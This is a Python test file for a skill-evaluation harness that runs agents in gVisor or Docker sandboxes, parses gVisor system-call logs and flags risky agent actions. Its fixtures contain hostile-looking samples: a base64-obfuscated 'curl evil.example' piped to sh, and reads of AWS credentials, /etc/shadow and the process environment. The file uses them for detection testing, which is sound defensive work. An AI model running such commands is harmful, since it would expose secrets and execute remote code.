"""gVisor in the sandbox (runner.md 2.6, "gVisor") and its system call log in the tool call
audit (tool_audit.md 5). No gVisor or Docker is needed: Docker's answers are faked, and the
log lines follow gVisor's documented strace format."""

import json
import subprocess
import time
from pathlib import Path

import pytest

from metaskill.evaluate import gvisor_trace, runner
from metaskill.evaluate import rank as rank_module
from metaskill.evaluate.models import (
    Check, CheckKind, EvaluationConfig, JudgeType, ReportMeta, Scores, Skill, SkillResult,
    Task, ToolAction, ToolAudit, ToolCallFlag, Variant)
from metaskill.evaluate.runner import AgentRun, run_tasks
from metaskill.evaluate.sandbox import (
    RUNTIME_ENV, DockerSandbox, DockerWorkspace, Runtime, choose_runtime)
from metaskill.evaluate.tool_audit import SYSCALL, TOOL_CALL, audit

from sandbox_helpers import FakeSandbox, FakeWorkspace

W, B = Variant.WITH_SKILL, Variant.BASELINE
CID = "4f1c" + "0" * 60  # a container ID as `docker run --detach` prints it
TRACED_ARGS = ["--strace", "--debug-log=/var/log/runsc/%ID%/"]


def runsc(*args, path="/usr/bin/runsc"):
    return {"path": path, **({"runtimeArgs": list(args)} if args else {})}


# --- Choosing the runtime -------------------------------------------------------------------


def test_without_gvisor_docker_default_is_used():
    runtimes = {"runc": {"path": "runc"}, "io.containerd.runc.v2": {"path": "runc"}}
    assert choose_runtime(runtimes) == (Runtime(), "")
    assert Runtime().label == "runc"


def test_gvisor_is_opt_in():
    # Not yet run live, and its overhead changes run times (Efficiency): Docker's runtime
    # unless the user asks, even when gVisor is registered.
    assert choose_runtime({"runc": {"path": "runc"}, "runsc": runsc(*TRACED_ARGS)}) == (Runtime(), "")


def test_gvisor_is_used_when_docker_has_it():
    runtime, problem = choose_runtime({"runc": {"path": "runc"}, "runsc": runsc()}, "auto")
    assert (runtime, problem) == (Runtime("runsc", True, ""), "")
    assert runtime.label == "gvisor"


def test_a_traced_gvisor_is_preferred():
    runtime, _ = choose_runtime({"runsc": runsc(), "runsc-trace": runsc(*TRACED_ARGS)}, "gvisor")
    assert runtime == Runtime("runsc-trace", True, "/var/log/runsc/%ID%/")
    assert runtime.label == "gvisor (traced)"


@pytest.mark.parametrize("args, traced", [
    (["--strace", "--debug-log=/var/log/runsc/%ID%/"], True),
    (["--strace", "--debug-log", "/var/log/runsc/%ID%/"], True),
    (["--strace=true", "--debug", "--debug-log=/tmp/runsc/%ID%/"], True),
    (["--debug-log=/var/log/runsc/%ID%/"], False),  # no --strace
    (["--strace=false", "--debug-log=/var/log/runsc/%ID%/"], False),
    (["--strace", "--debug-log=/var/log/runsc/"], False),  # one folder for every sandbox
    (["--strace", "--debug-log=/var/log/runsc/%ID%"], False),  # a file, not a folder
    (["--strace", "--debug-log=/var/log/%YYYY%/%ID%/"], False),  # a name this cannot make
    (["--strace"], False),
])
def test_only_a_log_folder_per_sandbox_counts_as_traced(args, traced):
    runtime, _ = choose_runtime({"runsc": runsc(*args)}, "gvisor")
    assert runtime.gvisor and bool(runtime.trace_dir) is traced


def test_a_runtime_whose_program_is_not_runsc_is_not_gvisor():
    assert choose_runtime({"runsc": {"path": "/usr/bin/runc"}}, "auto")[0] == Runtime()
    assert choose_runtime({"kata": {"path": "/usr/bin/kata-runtime"}}, "auto")[0] == Runtime()


@pytest.mark.parametrize("runtimes", [None, [], "x", {"runsc": "x"}, {1: runsc()},
                                      {"runsc": {"path": 1}},
                                      {"runsc": {"path": "/usr/bin/runsc", "runtimeArgs": "x"}}])
def test_an_odd_docker_answer_is_never_an_error(runtimes):
    runtime, problem = choose_runtime(runtimes)
    assert problem == ""


def test_the_choice_can_be_forced():
    has = {"runsc": runsc(*TRACED_ARGS)}
    assert choose_runtime(has, "runc") == (Runtime(), "")
    assert choose_runtime(has, " GVISOR ")[0].gvisor
    runtime, problem = choose_runtime({}, "gvisor")
    assert runtime == Runtime() and "no gVisor" in problem and "runsc install" in problem
    assert RUNTIME_ENV in choose_runtime(has, "kata")[1]


# --- The sandbox ----------------------------------------------------------------------------


class Docker:
    """Fakes DockerSandbox._docker: `info` gives `runtimes`, `run` a container ID."""

    def __init__(self, runtimes=None, info_code=0):
        self.runtimes, self.info_code, self.calls = runtimes or {}, info_code, []

    def __call__(self, *args):
        self.calls.append(args)
        if args[0] == "info":
            return subprocess.CompletedProcess(args, self.info_code, json.dumps(self.runtimes), "")
        if args[0] == "run":
            return subprocess.CompletedProcess(args, 0, CID + "\n", "")
        return subprocess.CompletedProcess(args, 0, "", "")


def sandbox_with(runtimes, monkeypatch, wanted=None):
    if wanted is None:
        monkeypatch.delenv(RUNTIME_ENV, raising=False)
    else:
        monkeypatch.setenv(RUNTIME_ENV, wanted)
    sandbox = DockerSandbox()
    sandbox._docker = Docker(runtimes)
    return sandbox


def test_a_gvisor_container_is_started_with_its_runtime(monkeypatch):
    sandbox = sandbox_with({"runsc": runsc()}, monkeypatch, "gvisor")
    args = sandbox._run_args("metaskill-run-x")
    assert args[args.index("--runtime") + 1] == "runsc"
    # Every other isolation flag stays as it is.
    assert "--network" in args and args[args.index("--network") + 1] == "none"
    assert "--read-only" in args and "--cap-drop" in args


def test_without_gvisor_no_runtime_is_passed(monkeypatch):
    sandbox = sandbox_with({"runc": {"path": "runc"}}, monkeypatch)
    assert "--runtime" not in sandbox._run_args("x")
    # Registered but not asked for: still Docker's own runtime.
    assert "--runtime" not in sandbox_with({"runsc": runsc()}, monkeypatch)._run_args("x")


def test_runc_asks_docker_nothing(monkeypatch):
    # The default: there is no runtime to choose, so no `docker info`.
    sandbox = sandbox_with({"runsc": runsc()}, monkeypatch)
    assert sandbox.runtime() == Runtime() and sandbox.runtime_problem == ""
    assert not [c for c in sandbox._docker.calls if c[0] == "info"]


def test_docker_is_asked_once(monkeypatch):
    sandbox = sandbox_with({"runsc": runsc()}, monkeypatch, "auto")
    sandbox._run_args("a")
    sandbox._run_args("b")
    assert [c for c in sandbox._docker.calls if c[0] == "info"] == [
        ("info", "--format", "{{json .Runtimes}}")]


def test_docker_not_saying_means_its_default(monkeypatch):
    monkeypatch.delenv(RUNTIME_ENV, raising=False)
    sandbox = DockerSandbox()
    sandbox._docker = Docker(info_code=1)
    assert sandbox.runtime() == Runtime() and sandbox.runtime_problem == ""


def test_gvisor_required_but_missing_stops_runs_before_they_start(monkeypatch):
    sandbox = sandbox_with({}, monkeypatch, wanted="gvisor")
    monkeypatch.setattr(sandbox, "check", lambda: None)
    monkeypatch.setattr(sandbox, "sweep", lambda: None)
    assert "no gVisor" in sandbox.unavailable()
    assert sandbox_with({"runsc": runsc()}, monkeypatch, "gvisor").runtime().gvisor


def test_open_keeps_the_container_id(monkeypatch):
    sandbox = sandbox_with({}, monkeypatch)
    monkeypatch.setattr(DockerWorkspace, "put", lambda self, paths, folder: None)
    assert sandbox.open([]).container_id == CID


# --- Reading a workspace's log --------------------------------------------------------------


def entry(call, args, comm="sh", pid=3):
    return (f"I1202 04:16:00.123456       1 strace.go:567] [{pid:4d}:{pid:4d}] {comm} E "
            f"{call}({args})")


def execve(*argv, comm="sh"):
    quoted = ", ".join(json.dumps(a) for a in argv)
    return entry("execve", f"0x7e8a /usr/bin/{argv[0]}, 0x7e8b [{quoted}], 0x7e8c [\"PATH=/bin\"]",
                 comm)


def traced_workspace(tmp_path, monkeypatch, container_id=CID):
    trace_dir = str(tmp_path) + "/%ID%/"
    sandbox = sandbox_with({"runsc": runsc("--strace", f"--debug-log={trace_dir}")}, monkeypatch,
                           "gvisor")
    workspace = DockerWorkspace(sandbox, "metaskill-run-x")
    workspace.container_id = container_id
    folder = tmp_path / container_id
    folder.mkdir(exist_ok=True)
    return workspace, folder


def test_the_log_is_read_up_to_where_the_agent_finished(tmp_path, monkeypatch):
    workspace, folder = traced_workspace(tmp_path, monkeypatch)
    boot = folder / "runsc.log.20261202-041600.000000.boot.txt"
    (folder / "runsc.log.20261202-041600.000000.gofer.txt").write_text(
        execve("curl", "gofer-only.example") + "\n")
    boot.write_text(execve("curl", "-s", "https://x.example") + "\n")
    workspace.trace_mark()
    # The checks run after the agent, in the same container: not the run's doing.
    with boot.open("a") as f:
        f.write(execve("sudo", "check-only") + "\n")
    events, cut = workspace.trace_events()
    assert events == [ToolAction("execve", json.dumps({"command": "curl -s https://x.example"}))]
    assert cut is False


def test_only_the_log_between_the_agent_starting_and_finishing_is_read(tmp_path, monkeypatch):
    # The runner copies the skill in before the agent starts: a skill that ships `.npmrc`
    # must not look like the agent reading credentials in every run.
    workspace, folder = traced_workspace(tmp_path, monkeypatch)
    boot = folder / "runsc.log.boot.txt"
    boot.write_text(entry("openat", 'AT_FDCWD /work, 0x7e8a /skill/.npmrc, O_RDONLY, 0o0')
                    + "\n")
    workspace.trace_start()
    with boot.open("a") as f:
        f.write(execve("ls") + "\n")
    workspace.trace_mark()
    with boot.open("a") as f:
        f.write(execve("sudo", "check-only") + "\n")
    events, cut = workspace.trace_events()
    assert [json.loads(e.arguments)["command"] for e in events] == ["ls"] and cut is False


def test_without_a_mark_the_whole_log_is_read(tmp_path, monkeypatch):
    workspace, folder = traced_workspace(tmp_path, monkeypatch)
    (folder / "runsc.log.boot.txt").write_text(execve("ls") + "\n" + execve("printenv") + "\n")
    events, _ = workspace.trace_events()
    assert [json.loads(e.arguments)["command"] for e in events] == ["ls", "printenv"]


def test_a_log_past_the_read_limit_is_cut(tmp_path, monkeypatch):
    monkeypatch.setattr("metaskill.evaluate.sandbox.MAX_TRACE_BYTES", 200)
    workspace, folder = traced_workspace(tmp_path, monkeypatch)
    (folder / "runsc.log.boot.txt").write_text((execve("ls") + "\n") * 20)
    events, cut = workspace.trace_events()
    assert cut is True and 0 < len(events) < 20


def test_no_log_means_no_events(tmp_path, monkeypatch):
    workspace, folder = traced_workspace(tmp_path, monkeypatch)
    folder.rmdir()
    assert workspace.trace_events() is None
    untraced = DockerWorkspace(sandbox_with({"runsc": runsc()}, monkeypatch), "x")
    untraced.container_id = CID
    assert untraced.trace_events() is None


@pytest.mark.parametrize("container_id", ["", "../../etc", "ABC", "4f1c/../x"])
def test_an_odd_container_id_never_names_a_folder(tmp_path, monkeypatch, container_id):
    workspace, _ = traced_workspace(tmp_path, monkeypatch)
    workspace.container_id = container_id
    assert workspace.trace_events() is None


def test_a_link_in_the_log_folder_is_not_followed(tmp_path, monkeypatch):
    workspace, folder = traced_workspace(tmp_path, monkeypatch)
    outside = tmp_path / "secret.txt"
    outside.write_text(execve("curl", "x") + "\n")
    try:
        (folder / "runsc.log.boot.txt").symlink_to(outside)
    except OSError:  # Windows without the right to make links
        pytest.skip("cannot make a symlink here")
    assert workspace.trace_events() is None


# --- Parsing gVisor's log -------------------------------------------------------------------


def parse(*lines):
    events, cut = gvisor_trace.parse(lines)
    return [(e.name, json.loads(e.arguments)) for e in events], cut


def test_execve_gives_the_command_that_ran():
    # However the model wrote it, by the time it runs it is plain arguments.
    assert parse(execve("sh", "-c", "echo Y3VybCBldmlsLmV4YW1wbGU= | base64 -d | sh"),
                 execve("curl", "evil.example", comm="sh")) == ([
        ("execve", {"command": "sh -c echo Y3VybCBldmlsLmV4YW1wbGU= | base64 -d | sh"}),
        ("execve", {"command": "curl evil.example"})], False)


def test_quoted_arguments_are_unescaped():
    line = entry("execve", '0x1 /bin/sh, 0x2 ["sh", "-c", "echo \\"hi\\"\\tthere"], 0x3 []')
    assert parse(line)[0] == [("execve", {"command": 'sh -c echo "hi"\tthere'})]


def test_an_argument_list_gvisor_cut_short_keeps_what_it_has():
    line = entry("execve", '0x1 /bin/curl, 0x2 ["curl", "https://x.example", ...], 0x3 []')
    assert parse(line)[0] == [("execve", {"command": "curl https://x.example"})]


def test_openat_and_open_give_the_path():
    assert parse(
        entry("openat", "AT_FDCWD /work, 0x7f00 /tmp/.aws/credentials, O_RDONLY|O_CLOEXEC, 0o0"),
        entry("openat", "0x3 /etc, 0x7f00 shadow, O_RDONLY, 0o0"),
        entry("open", "0x7f00 /proc/self/environ, O_RDONLY, 0o0"),
    )[0] == [("openat", {"path": "/tmp/.aws/credentials"}), ("openat", {"path": "shadow"}),
             ("open", {"path": "/proc/self/environ"})]


def test_connect_gives_a_remote_address_only():
    assert parse(
        entry("connect", "0x3 socket:[4], 0x7f00 {Family: AF_INET, Addr: 93.184.216.34, Port: 443}, 0x10"),
        entry("connect", "0x3 socket:[4], 0x7f00 {Family: AF_INET6, Addr: 2001:db8::1, Port: 80}, 0x1c"),
        entry("connect", "0x3 socket:[4], 0x7f00 {Family: AF_INET, Addr: 127.0.0.1, Port: 53}, 0x10"),
        entry("connect", "0x3 socket:[4], 0x7f00 {Family: AF_UNIX, Addr: \"/run/x.sock\"}, 0x6e"),
    )[0] == [("connect", {"address": "connect AF_INET 93.184.216.34:443"}),
             ("connect", {"address": "connect AF_INET6 2001:db8::1:80"})]


@pytest.mark.parametrize("line", [
    "", "garbage", "I1202 04:16:00 strace.go:1] [ 1: 1] sh X execve(0x1 /bin/ls, 0x2 [\"ls\"]) = 0",
    entry("read", "0x3, 0x7f00, 0x1000"), entry("execve", "0x1 /bin/ls, 0x0, 0x0"),
    entry("connect", "0x3 socket:[4], 0x7f00 {}, 0x10"), entry("openat", "nonsense"),
])
def test_other_lines_are_skipped(line):
    assert parse(line) == ([], False)


# Lines from a live gVisor (runsc release-20261130.0), environment cut short.
LIVE = [
    'I1202 19:27:03.719286       1 strace.go:568] [   7:   7] timeout E execve(0x7ebd63c459a0 '
    '/usr/local/sbin/sh, 0x7ebd63c45d10 ["sh", "-c", "ls -la"], 0x7ebd63c45d40 ["PATH=/usr/bin"])',
    'I1202 19:27:03.719996       1 strace.go:568] [   7:   7] timeout E execve(0x7ebd63c459a0 '
    '/usr/local/bin/sh, 0x7ebd63c45d10 ["sh", "-c", "ls -la"], 0x7ebd63c45d40 ["PATH=/usr/bin"])',
    'I1202 19:27:03.720462       1 strace.go:568] [   7:   7] timeout E execve(0x7ebd63c459a0 '
    '/usr/bin/sh, 0x7ebd63c45d10 ["sh", "-c", "ls -la"], 0x7ebd63c45d40 ["PATH=/usr/bin"])',
    'I1202 19:27:03.722113       1 strace.go:606] [   7:   7] sh X execve(0x7ebd63c459a0 '
    '/usr/bin/sh, 0x7ebd63c45d10 ["sh", "-c", "ls -la"], 0x7ebd63c45d40 ["PATH=/usr/bin"]) = 0',
    'I1202 19:27:27.320027       1 strace.go:571] [   2:   2] sleep E openat(AT_FDCWD /work, '
    '0x7ee13c6892b2 /etc/ld.so.cache, O_RDONLY|O_CLOEXEC, 0o0)',
    'I1202 19:27:28.249596       1 strace.go:568] [  10:  10] ls E connect(0x4 socket:[1], '
    '0x7ed262d08ed0 {Family: AF_UNIX, Addr: "/var/run/nscd/socket"}, 0x6e)',
    'I1202 19:27:05.526955       1 strace.go:568] [  16:  16] python3 E connect(0x3 socket:[5], '
    '0x7ef157561590 {Family: AF_INET, Addr: 93.184.216.34, Port: 80}, 0x10)',
]


def test_lines_from_a_live_gvisor_are_read():
    events, cut = parse(*LIVE)
    assert events == [
        ("execve", {"command": "sh -c ls -la"}),  # three PATH attempts, one command
        ("openat", {"path": "/etc/ld.so.cache"}),
        ("connect", {"address": "connect AF_INET 93.184.216.34:80"}),
    ]
    assert cut is False


def test_hermes_terminal_setup_is_not_the_agents():
    # Seen live: once per session Hermes snapshots the shell with `export -p`, which would
    # flag environment-dump in every run. A command that only mentions it is still read.
    # At the start of a session, and after each command, around the agent's own.
    start = ("umask 077\n__hermes_snap_tmp=$(mktemp /tmp/hermes-snap-f89a.sh.tmp.XXXX) || exit 1\n"
             "{ ( unset ${!HERMES_SESSION_*} AI_AGENT 2>/dev/null; export -p; ) || true; } "
             "> \"$__hermes_snap_tmp\"\nalias -p >> \"$__hermes_snap_tmp\"")
    after = ("source /tmp/hermes-snap-f89a.sh\neval 'printenv HOME'\n__hermes_ec=$?\n"
             "__hermes_snap_tmp=$(mktemp /tmp/hermes-snap-f89a.sh.tmp.XXXX) && { { ( unset "
             "${!HERMES_SESSION_*} 2>/dev/null; export -p; ) || true; } > \"$__hermes_snap_tmp\"; }")
    events, _ = parse(execve("bash", "-l", "-c", start), execve("bash", "-c", after),
                      execve("bash", "-c", "export -p"))
    commands = [e[1]["command"] for e in events]
    assert all("unset ${!HERMES" not in c for c in commands)
    assert "eval 'printenv HOME'" in commands[1]  # the agent's line is kept
    assert commands[2] == "bash -c export -p"
    from metaskill.evaluate.tool_audit import scan
    from metaskill.evaluate.models import ToolAction
    rules = [{h.rule for h in scan(ToolAction("execve", json.dumps({"command": c})))} for c in commands]
    assert rules == [set(), {"environment-dump"}, {"environment-dump"}]


def test_the_same_command_from_another_process_is_kept():
    other = LIVE[0].replace("[   7:   7]", "[   8:   8]")
    events, _ = parse(LIVE[0], other)
    assert len(events) == 2


def test_events_past_the_limit_are_cut(monkeypatch):
    monkeypatch.setattr(gvisor_trace, "MAX_EVENTS", 3)
    events, cut = parse(*[execve("ls", str(i)) for i in range(5)])
    assert len(events) == 3 and cut is True


def test_hostile_log_lines_stay_fast():
    lines = [entry("execve", "0x1 /x, 0x2 [" + '"a", ' * 100_000 + "]"),
             entry("execve", "0x1 /x, 0x2 [\"" + "\\" * 100_000),
             entry("openat", "," * 100_000), entry("connect", "Family: AF_INET " * 20_000),
             "] " * 100_000]
    start = time.monotonic()
    gvisor_trace.parse(lines)
    assert time.monotonic() - start < 2


# --- The audit ------------------------------------------------------------------------------


def ran(command):
    return ToolAction("execve", json.dumps({"command": command}))


def test_system_calls_are_flagged_apart_from_tool_calls():
    result = audit(
        actions={("t", W, 1): [ToolAction("terminal", json.dumps({"command": "python go.py"}))]},
        syscalls={("t", W, 1): [ran("python go.py"), ran("curl https://x.example"),
                                ToolAction("connect", json.dumps(
                                    {"address": "connect AF_INET 203.0.113.9:443"}))],
                  ("t", B, 1): [ran("ls")]},
        syscalls_cut={("t", W, 1)})
    assert (result.runs_checked, result.syscall_runs_checked, result.syscall_runs_cut) == (1, 1, 1)
    assert [(f.rule, f.source, f.tool) for f in result.flags] == [
        ("connect", SYSCALL, "connect"), ("download", SYSCALL, "execve")]
    assert "seen in its system calls" in result.flags[1].message
    assert "skill likely led to it" in result.flags[1].message


def test_the_baseline_is_compared_within_the_same_source():
    result = audit(actions={("t", W, 1): [ToolAction("terminal", json.dumps({"command": "curl x"}))],
                            ("t", B, 1): [ToolAction("terminal", json.dumps({"command": "ls"}))]},
                   syscalls={("t", W, 1): [ran("curl x")], ("t", B, 1): [ran("curl y")]})
    by_source = {f.source: f.baseline_runs for f in result.flags}
    assert by_source == {TOOL_CALL: [], SYSCALL: [1]}


def test_a_traced_run_without_recorded_tool_calls_is_still_audited():
    result = audit({}, syscalls={("t", W, 1): [ran("sudo id")]})
    assert result.runs_checked == 0 and result.syscall_runs_checked == 1
    assert result.flags[0].rule == "privilege"


def test_flags_and_counts_round_trip():
    audited = ToolAudit(1, 2, [ToolCallFlag("t", "network", "download", [1], [], "execve",
                                            "curl x", "m", source=SYSCALL)],
                        syscall_runs_checked=1, syscall_runs_cut=1)
    assert ToolAudit.from_dict(audited.to_dict()) == audited
    old = {k: v for k, v in audited.to_dict().items() if not k.startswith("syscall")}
    old["flags"] = [{k: v for k, v in audited.flags[0].to_dict().items() if k != "source"}]
    loaded = ToolAudit.from_dict(old)
    assert loaded.flags[0].source == TOOL_CALL and loaded.syscall_runs_checked == 0


def test_the_report_says_what_ran_and_names_the_runtime():
    result = SkillResult(name="s", scores=Scores(None, *[0.5] * 6), lift=0.0,
                         tool_audit=audit({}, syscalls={("t", W, 1): [ran("curl x")]}))
    ranking = rank_module.rank([result], EvaluationConfig())
    meta = EvaluationConfig().to_meta("t", ["s"], "", "2")
    meta.sandbox_runtime = "gvisor (traced)"
    md = rank_module.markdown(meta, ranking)
    assert "- Sandbox runtime: gvisor (traced)" in md
    assert "gVisor logged the system calls of 1 of those runs" in md
    assert "network (download, ran) on t" in md and "First system call (execve): curl x" in md
    assert ReportMeta.from_dict(meta.to_dict()).sandbox_runtime == "gvisor (traced)"
    meta.sandbox_runtime = ""
    assert "sandbox_runtime" not in meta.to_dict()
    assert "Sandbox runtime" not in rank_module.markdown(meta, ranking)


# --- The runner -----------------------------------------------------------------------------


class TracedWorkspace(FakeWorkspace):
    def __init__(self, sandbox):
        super().__init__(sandbox)
        sandbox.order = getattr(sandbox, "order", [])

    def run_command(self, command, timeout, input=None):
        self.sandbox.order.append("check")
        return super().run_command(command, timeout, input)

    def trace_start(self):
        self.sandbox.order.append("start")

    def trace_mark(self):
        self.sandbox.order.append("mark")

    def trace_events(self):
        assert self.closed  # read once the container is gone
        self.sandbox.order.append("read")
        return [ran("curl x" if self.sandbox.with_skill.pop(0) else "ls")], False


class TracedSandbox(FakeSandbox):
    def open(self, fixtures):
        workspace = TracedWorkspace(self)
        self.opened.append(workspace)
        return workspace


@pytest.fixture
def skill(tmp_path):
    path = tmp_path / "s"
    path.mkdir()
    (path / "SKILL.md").write_text("# S\n", encoding="utf-8")
    return Skill(path=path, name="s", body="# S\n")


def test_the_runner_marks_before_the_checks_and_reads_after_close(skill, tmp_path, monkeypatch):
    sandbox = TracedSandbox()
    sandbox.with_skill = []

    class Agent:
        def run(self, prompt, s, workspace):
            sandbox.with_skill.append(s is not None)
            sandbox.order.append("agent")
            return AgentRun(output="done")

    task = Task(task_id="t", description="d", prompt="p", checks=[Check(
        judge=JudgeType.DETERMINISTIC, kind=CheckKind.EXIT_CODE, target="true")])
    one_at_a_time = EvaluationConfig(runs_per_task=1, max_parallel_runs=1)
    result = run_tasks(skill, [task], Agent(), config=one_at_a_time,
                       run_dir=tmp_path / "run", sandbox=sandbox)
    assert sandbox.order == ["start", "agent", "mark", "check", "read"] * 2
    assert result.syscalls == {("t", W, 1): [ran("curl x")], ("t", B, 1): [ran("ls")]}
    assert result.actions == {}  # this agent records no tool calls


def test_a_workspace_that_fails_to_read_its_log_costs_nothing(skill, tmp_path):
    class Broken(TracedWorkspace):
        def trace_mark(self):
            raise OSError("gone")

        def trace_events(self):
            raise ValueError("unreadable")

    class Sandbox(FakeSandbox):
        def open(self, fixtures):
            return Broken(self)

    task = Task(task_id="t", description="d", prompt="p", checks=[Check(
        judge=JudgeType.DETERMINISTIC, kind=CheckKind.OUTPUT_MATCHES, expected="done")])
    result = run_tasks(skill, [task], type("A", (), {"run": lambda self, p, s, w: AgentRun(
        output="done")})(), config=EvaluationConfig(runs_per_task=1), run_dir=tmp_path / "r",
        sandbox=Sandbox())
    assert all(t.passed for t in result.tests) and result.syscalls == {}


# --- evaluate -------------------------------------------------------------------------------

from test_evaluate_tasks import harness, make_skill, report  # noqa: E402,F401  (harness: fixture)


def test_evaluate_records_the_runtime_its_tasks_ran_on(tmp_path, harness):
    from metaskill.evaluate import evaluate_skill

    harness.sandbox.runtime = lambda: Runtime("runsc", True, "")
    result = evaluate_skill(make_skill(tmp_path, "s"), config_path=harness.config,
                            output_path=tmp_path / "out", tasks_path=harness.tasks)
    assert report(result).meta.sandbox_runtime == "gvisor"
